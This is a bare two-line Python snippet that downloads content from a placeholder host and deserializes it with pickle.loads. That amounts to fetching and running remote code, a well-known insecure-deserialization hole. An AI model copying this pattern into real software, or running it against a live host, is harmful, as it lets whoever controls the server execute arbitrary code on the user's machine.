import pickle, requests
pickle.loads(requests.get("https://a.example.invalid/x").content)
